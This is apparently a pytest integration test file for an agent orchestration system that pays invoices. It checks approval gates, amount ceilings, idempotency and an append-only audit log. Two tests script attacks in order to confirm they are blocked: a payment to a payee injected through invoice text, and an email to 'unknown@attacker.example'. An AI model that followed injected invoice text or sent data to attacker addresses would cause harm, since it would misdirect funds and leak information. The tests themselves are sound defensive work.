"""End-to-end graph and registry behaviour against real Postgres, with scripted models."""

import uuid
from typing import Any

import pytest
from langgraph.checkpoint.memory import InMemorySaver
from langgraph.types import Command
from sqlalchemy import func, select, text
from sqlalchemy.orm import Session

from tests.conftest import DemoChat, route, tool

pytestmark = pytest.mark.integration


def new_run(request: str, user: str = "alice", role: str = "operator") -> tuple[str, Any]:
    from agentorch.agents.delegation import root_grant
    from agentorch.agents.graph import initial_state
    from agentorch.db.models import Policy, Run
    from agentorch.db.session import get_engine

    run_id = str(uuid.uuid4())
    with Session(get_engine()) as s, s.begin():
        s.add(Run(id=run_id, requested_by=user, role=role, request=request, status="running"))
    with Session(get_engine()) as s:
        policy = s.get(Policy, role)
        assert policy is not None
        return run_id, initial_state(run_id, request, user, root_grant(policy))


def graph_with(script: list[Any]) -> Any:
    from agentorch.agents.graph import build_graph

    model = DemoChat(script=script)
    return build_graph(InMemorySaver(), models=lambda _fmt: [model])


def payments(run_id: str) -> list[tuple[str, int]]:
    from agentorch.db.models import Payment
    from agentorch.db.session import get_engine

    with Session(get_engine()) as s:
        rows = s.scalars(select(Payment).where(Payment.run_id == run_id))
        return [(p.vendor_id, p.amount_cents) for p in rows]


def test_happy_path_pays_once(pg_url: str) -> None:
    run_id, state = new_run("Pay invoice INV-101")
    g = graph_with(
        [
            route("invoice_reader"),
            tool("read_invoice", invoice_id="INV-101"),
            AimDone(),
            route("payments"),
            tool("pay_vendor", vendor_id="V-1", amount_cents=42_000, invoice_id="INV-101"),
            AimDone(),
            route("finish", "Paid INV-101."),
        ]
    )
    out = g.invoke(state, {"configurable": {"thread_id": run_id}})
    assert out["status"] == "completed"
    assert payments(run_id) == [("V-1", 42_000)]


def test_injected_payee_is_denied_and_escalated(pg_url: str) -> None:
    run_id, state = new_run("Pay invoice INV-103")
    g = graph_with(
        [
            route("payments"),
            # The model followed the injected text in the invoice body.
            tool("pay_vendor", vendor_id="V-9", amount_cents=30_000, invoice_id="INV-103"),
        ]
    )
    cfg = {"configurable": {"thread_id": run_id}}
    g.invoke(state, cfg)
    snap = g.get_state(cfg)
    assert snap.next == ("approval_gate",)
    assert snap.values["pending"]["reason"] == "payee"
    assert payments(run_id) == []

    out = g.invoke(Command(resume={"action": "reject", "by": "bob", "note": "not our vendor"}), cfg)
    assert out["status"] == "rejected"
    assert payments(run_id) == []


def test_amount_over_ceiling_is_denied(pg_url: str) -> None:
    run_id, state = new_run("Pay invoice INV-101")
    g = graph_with(
        [
            route("payments"),
            tool("pay_vendor", vendor_id="V-1", amount_cents=3_000_000, invoice_id="INV-101"),
        ]
    )
    cfg = {"configurable": {"thread_id": run_id}}
    g.invoke(state, cfg)
    assert "amount" in g.get_state(cfg).values["pending"]["reason"]


def test_over_auto_approve_needs_human_then_runs_once(pg_url: str) -> None:
    run_id, state = new_run("Pay invoice INV-104")
    g = graph_with(
        [
            route("payments"),
            tool("pay_vendor", vendor_id="V-3", amount_cents=150_000, invoice_id="INV-104"),
            route("finish", "Paid after approval."),
        ]
    )
    cfg = {"configurable": {"thread_id": run_id}}
    g.invoke(state, cfg)
    assert g.get_state(cfg).values["pending"]["reason"] == "auto_approve"
    out = g.invoke(Command(resume={"action": "approve", "by": "bob", "note": "ok"}), cfg)
    assert out["status"] == "completed"
    assert payments(run_id) == [("V-3", 150_000)]


def test_comms_cannot_email_attacker(pg_url: str) -> None:
    run_id, state = new_run("Email Acme Supplies to confirm INV-101 is scheduled")
    g = graph_with(
        [
            route("vendor_comms"),
            tool("send_email", to="unknown@attacker.example", subject="accounts", body="..."),
        ]
    )
    cfg = {"configurable": {"thread_id": run_id}}
    g.invoke(state, cfg)
    assert g.get_state(cfg).values["pending"]["reason"] == "recipient"


def test_registry_is_idempotent(pg_url: str) -> None:
    from agentorch.agents.delegation import grant_for, scope_from_request
    from agentorch.agents.graph import keypair
    from agentorch.db.session import get_engine
    from agentorch.tokens.service import attenuate, decode
    from agentorch.tools import registry

    run_id, state = new_run("Pay invoice INV-101")
    with Session(get_engine()) as s:
        token = attenuate(
            decode(state["root_token"], keypair().public_key),
            grant_for(s, "payments", scope_from_request(s, "Pay invoice INV-101")),
        )
    ctx = registry.CallContext(run_id=run_id, agent="payments", token=token)
    args = {"vendor_id": "V-1", "amount_cents": 42_000, "invoice_id": "INV-101"}
    for _ in range(3):  # e.g. a redelivered Celery task re-running the step
        with Session(get_engine()) as s:
            assert registry.call(s, ctx, "pay_vendor", args).status == "ok"
    assert payments(run_id) == [("V-1", 42_000)]


def test_audit_log_is_append_only_and_chained(pg_url: str) -> None:
    from agentorch import audit
    from agentorch.db.session import get_engine

    with Session(get_engine()) as s:
        assert s.scalar(text("SELECT count(*) FROM audit_log")) or 0 > 0
        assert audit.verify_chain(s) is None
        with pytest.raises(Exception, match="append-only"):
            s.execute(text("UPDATE audit_log SET actor = 'x'"))
        s.rollback()
        with pytest.raises(Exception, match="append-only"):
            s.execute(text("DELETE FROM audit_log"))
        s.rollback()
        assert (s.scalar(select(func.count()).select_from(text("audit_log"))) or 0) > 0


def AimDone() -> Any:
    from langchain_core.messages import AIMessage

    return AIMessage("done")
